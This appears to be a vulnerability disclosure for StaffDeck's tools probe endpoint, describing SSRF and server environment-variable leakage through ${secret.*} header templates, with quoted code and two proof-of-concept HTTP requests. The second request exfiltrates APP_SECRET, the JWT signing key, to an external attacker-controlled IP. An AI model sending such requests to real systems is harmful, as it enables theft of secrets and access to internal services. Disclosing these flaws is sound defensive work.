# StaffDeck tools probe endpoint SSRF + server environment variable disclosure

## Vulnerability Introduction

The `POST /api/enterprise/tools/probe` endpoint of StaffDeck allows any signed-in member to send probe requests: the request body `url` is not validated at all and is requested directly by the server, with the response body echoed back in `data_preview` (SSRF); meanwhile `${secret.NAME}` in `headers` is expanded by `os.getenv()` to server process environment variables before being sent. A regular member can therefore request arbitrary addresses and exfiltrate server environment variables (e.g. `APP_SECRET`) to an attacker-controlled address.

**CWE:** CWE-918, CWE-200 · **CVSS 3.1:** 7.7 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`) · **Affected version:** OpenBMB/StaffDeck @ 7adc7c84 · **Repository:** https://github.com/OpenBMB/StaffDeck

## vulnerability analysis

**Entry file：** `backend/app/api/tools.py:315-333` — the http branch of probe takes `url` from the request body and sends the request directly (no host/IP validation); the response body is written to `data_preview` via `_response_preview(response)` and returned (345-357).

![api/tools.py 317-321 — probe resolves the request headers (including ${secret.*}) before sending the request to the user-supplied url](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-225312.png)

```python
url = _normalize_probe_url(request.url)
...
headers = executor._request_headers(
    url,
    executor._resolve_headers(request.headers, request.auth),
    normalized_tool_base_url=get_settings().normalized_tool_base_url,
)
timeout_seconds = _probe_timeout_seconds(request)
with httpx.Client(timeout=timeout_seconds) as client:
    ...
    response = client.request(
        request.method.upper(), url, headers=headers, json=request.sample_arguments
    )
data_preview = _response_preview(response)
```

**`_normalize_probe_url`** (`backend/app/api/tools.py:737-741`) — only prefixes `/`-relative paths; any other URL is returned as-is, with no private-network check.

![api/tools.py 737-741 — _normalize_probe_url returns arbitrary URLs as-is](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-225110.png)

**Environment variable template expansion：** `backend/app/tools/tool_executor.py:649-653` — `_resolve_secret()` uses `os.getenv(match.group(1), "")` to replace `${secret.XXX}` with server process environment variables.

![tools/tool_executor.py 649-653 — _resolve_secret expands ${secret.*} via os.getenv](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-225150.png)

```python
def _resolve_secret(self, value: str) -> str:
    def repl(match: re.Match[str]) -> str:
        return os.getenv(match.group(1), "")

    return SECRET_PATTERN.sub(repl, value)
```

(`SECRET_PATTERN = re.compile(r"\$\{secret\.([A-Z0-9_]+)\}")` at `tool_executor.py:27`; `_resolve_headers` applies `_resolve_secret` to every field of `headers` / `auth`, `tool_executor.py:587-612`. `APP_SECRET` is also the JWT signing key, `security/auth.py:97`.)

![tools/tool_executor.py 587-612 — _resolve_headers applies _resolve_secret to every header and auth field](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-225212.png)
![tools/tool_executor.py 27 — SECRET_PATTERN definition](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-225134.png)

## Vulnerability reproduction

### data packet (SSRF: arbitrary url, response echoed)

```http
POST /api/enterprise/tools/probe HTTP/1.1
Host: 127.0.0.1:5173
Authorization: Bearer <user_demo token>
Content-Type: application/json

{"tenant_id":"tenant_demo","name":"ssrf_poc","tool_type":"http","method":"POST","url":"http://127.0.0.1:8899/ssrf-test","headers":{"X-Test":"1"},"auth":{},"sample_arguments":{"a":1}}
```

The server requests `url` and returns the response body as `data_preview`:

```json
{"success":true,"status_code":200,"data_preview":{"ok":true,"hit":true,"method":"POST","path":"/ssrf-test","time":1797346142},"inferred_output_schema":{"type":"object","properties":{"ok":{"type":"boolean"},"hit":{"type":"boolean"},"method":{"type":"string"},"path":{"type":"string"},"time":{"type":"integer"}},"required":["ok","hit","method","path","time"]},"error":null}
```

![SSRF request → response 200, data_preview echoes the internal listener response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-224930.png)

![attacker listener receives POST /ssrf-test from the app (python-httpx)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-224937.png)

### data packet (${secret.X} template → server environment variable exfiltration)

```http
POST /api/enterprise/tools/probe HTTP/1.1
Host: 127.0.0.1:5173
Authorization: Bearer <user_demo token>
Content-Type: application/json

{"tenant_id":"tenant_demo","name":"secret_leak_poc","tool_type":"http","method":"POST","url":"http://47.99.65.58/sd_secret_poc_20261215","headers":{"X-Probe":"${secret.APP_SECRET}"},"auth":{},"sample_arguments":{"a":1}}
```

The server expands the value of `APP_SECRET` into the `X-Probe` request header and sends it to `http://47.99.65.58/sd_secret_poc_20261215`; the attacker VPS receives the request (response is nginx 404).

![VPS access log — request from StaffDeck (python-httpx) arrives at POST /sd_secret_poc_20261215](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-224647.png)
